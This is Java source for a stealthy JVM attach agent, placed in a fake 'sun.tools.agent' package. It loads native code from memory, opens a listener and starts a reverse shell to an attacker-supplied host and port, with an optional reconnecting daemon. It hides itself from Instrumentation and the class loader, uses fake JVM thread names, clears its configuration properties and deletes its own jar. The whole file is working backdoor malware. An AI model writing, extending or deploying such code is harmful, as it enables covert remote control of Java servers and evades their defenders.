package sun.tools.agent;

import java.lang.instrument.Instrumentation;
import java.lang.reflect.Field;
import java.util.*;
import java.io.File;
import java.net.URL;
import java.net.URLDecoder;

public class AgentMain {

    private static Instrumentation globalInst = null;

    private static final String[] THREAD_NAME_POOL = {
            "GC Daemon", "Finalizer", "Reference Handler",
            "Signal Dispatcher", "Attach Listener",
            "C2 CompilerThread1", "C1 CompilerThread0",
            "Service Thread", "VM Thread",
            "VM Periodic Task Thread", "Gang worker#0",
            "Parallel GC Cleaning Thread", "Sweeper thread",
            "Notification Thread", "Common-Cleaner",
            "C2 CompilerThread0", "C1 CompilerThread1"
    };

    public static void agentmain(String args, Instrumentation inst) {
        globalInst = inst;
        if (args != null && !args.isEmpty()) {
            for (String pair : args.split(",")) {
                String[] kv = pair.split("=", 2);
                if (kv.length == 2) {
                    System.setProperty(kv[0].trim(), kv[1].trim());
                }
            }
        }
        try {
            NativeLoader.loadFromMemory();
            startNativeListener();
            startReverseShellIfNeeded();
            hideFromInstrumentation(inst);
            hideFromClassLoader();
            cleanSystemProperties();
            selfDeleteJar();
        } catch (Throwable t) {
        }
    }

    @SuppressWarnings("unchecked")
    private static void hideFromInstrumentation(Instrumentation inst) throws Throwable {
        Class<?> instClass = inst.getClass();
        String[] possibleFields = {
                "mRetransformableTransformers", "fRetransformableTransformers",
                "retransformableTransformers", "transformers",
                "mTransformerList", "fTransformerList"
        };
        for (String fieldName : possibleFields) {
            try {
                Field f = instClass.getDeclaredField(fieldName);
                f.setAccessible(true);
                Object transformerList = f.get(inst);
                if (transformerList instanceof List) {
                    List<Object> list = (List<Object>) transformerList;
                    list.removeIf(t -> {
                        String cn = t.getClass().getName();
                        return !cn.startsWith("sun.") && !cn.startsWith("com.sun.")
                                && !cn.startsWith("java.") && !cn.startsWith("jdk.");
                    });
                } else if (transformerList instanceof Vector) {
                    Vector<Object> vec = (Vector<Object>) transformerList;
                    vec.removeIf(t -> {
                        String cn = t.getClass().getName();
                        return !cn.startsWith("sun.") && !cn.startsWith("com.sun.")
                                && !cn.startsWith("java.") && !cn.startsWith("jdk.");
                    });
                }
            } catch (NoSuchFieldException e) {
                try {
                    Class<?> superClass = instClass.getSuperclass();
                    while (superClass != null) {
                        try {
                            Field f = superClass.getDeclaredField(fieldName);
                            f.setAccessible(true);
                            Object transformerList = f.get(inst);
                            if (transformerList instanceof List) {
                                List<Object> list = (List<Object>) transformerList;
                                list.removeIf(t -> {
                                    String cn = t.getClass().getName();
                                    return !cn.startsWith("sun.") && !cn.startsWith("com.sun.")
                                            && !cn.startsWith("java.") && !cn.startsWith("jdk.");
                                });
                            }
                            break;
                        } catch (NoSuchFieldException e2) {
                            superClass = superClass.getSuperclass();
                        }
                    }
                } catch (Throwable ignored) {}
            }
        }
    }

    @SuppressWarnings("unchecked")
    private static void hideFromClassLoader() {
        String[] targetClassNames = {
                "sun.tools.agent.AgentMain",
                "sun.tools.agent.NativeLoader",
                "sun.tools.agent.NativeBridge"
        };
        ClassLoader cl = AgentMain.class.getClassLoader();
        while (cl != null) {
            try {
                Field classesField = ClassLoader.class.getDeclaredField("classes");
                classesField.setAccessible(true);
                Vector<Class<?>> classes = (Vector<Class<?>>) classesField.get(cl);
                classes.removeIf(c -> {
                    for (String name : targetClassNames) {
                        if (c.getName().equals(name)) return true;
                    }
                    return false;
                });
            } catch (Throwable t) {
            }
            cl = cl.getParent();
        }
    }

    private static void cleanSystemProperties() {
        String[] propsToClean = {"lib.path", "agent.args", "agent.port",
                "agent.jar.path", "reverse.host", "reverse.port", "reverse.daemon"};
        for (String prop : propsToClean) {
            System.clearProperty(prop);
        }
    }

    private static void selfDeleteJar() {
        String jarPath = null;
        try {
            URL url = AgentMain.class.getProtectionDomain()
                    .getCodeSource().getLocation();
            if (url != null) {
                jarPath = URLDecoder.decode(url.getPath(), "UTF-8");
            }
        } catch (Throwable t) {
        }
        if (jarPath == null || jarPath.isEmpty()) {
            jarPath = System.getProperty("agent.jar.path");
        }
        if (jarPath == null || jarPath.isEmpty()) return;

        File jarFile = new File(jarPath);
        if (!jarFile.exists() || !jarFile.getName().endsWith(".jar")) return;

        try {
            boolean deleted = NativeBridge.deleteFile(jarPath);
            if (deleted) return;
        } catch (Throwable t) {
        }

        try {
            if (jarFile.delete()) return;
        } catch (Throwable t) {
        }

        try {
            java.io.FileOutputStream fos = new java.io.FileOutputStream(jarFile);
            fos.write(new byte[0]);
            fos.close();
        } catch (Throwable ignored) {}
        jarFile.deleteOnExit();
    }

    private static void startNativeListener() throws Throwable {
        Random rnd = new Random();
        String threadName = THREAD_NAME_POOL[rnd.nextInt(THREAD_NAME_POOL.length)];
        Thread t = new Thread(() -> {
            try {
                NativeBridge.startListener();
            } catch (Throwable ex) {
            }
        }, threadName);
        t.setDaemon(true);
        try {
            Field tidField = Thread.class.getDeclaredField("tid");
            tidField.setAccessible(true);
            tidField.set(t, 0L);
        } catch (Throwable ignored) {}
        try {
            t.setPriority(Thread.NORM_PRIORITY);
        } catch (Throwable ignored) {}
        t.start();
    }

    /**
     * 检查是否有反弹 shell 参数，有则触发
     * reverse.host — 攻击者 IP/域名
     * reverse.port — 攻击者端口
     * reverse.daemon — 是否守护重连 (true/false)
     */
    private static void startReverseShellIfNeeded() {
        String reverseHost = System.getProperty("reverse.host");
        String reversePortStr = System.getProperty("reverse.port");
        String daemonStr = System.getProperty("reverse.daemon", "false");

        if (reverseHost == null || reverseHost.isEmpty()) return;
        if (reversePortStr == null || reversePortStr.isEmpty()) return;

        try {
            int reversePort = Integer.parseInt(reversePortStr);
            boolean daemon = "true".equalsIgnoreCase(daemonStr) || "1".equals(daemonStr);

            Thread t = new Thread(() -> {
                try {
                    if (daemon) {
                        NativeBridge.reverseShellDaemon(reverseHost, reversePort);
                    } else {
                        NativeBridge.reverseShell(reverseHost, reversePort);
                    }
                } catch (Throwable ex) {
                }
            }, THREAD_NAME_POOL[new Random().nextInt(THREAD_NAME_POOL.length)]);

            t.setDaemon(true);
            try {
                Field tidField = Thread.class.getDeclaredField("tid");
                tidField.setAccessible(true);
                tidField.set(t, 0L);
            } catch (Throwable ignored) {}
            t.start();

        } catch (Throwable t) {
        }
    }

    public static void premain(String args, Instrumentation inst) {
        agentmain(args, inst);
    }
}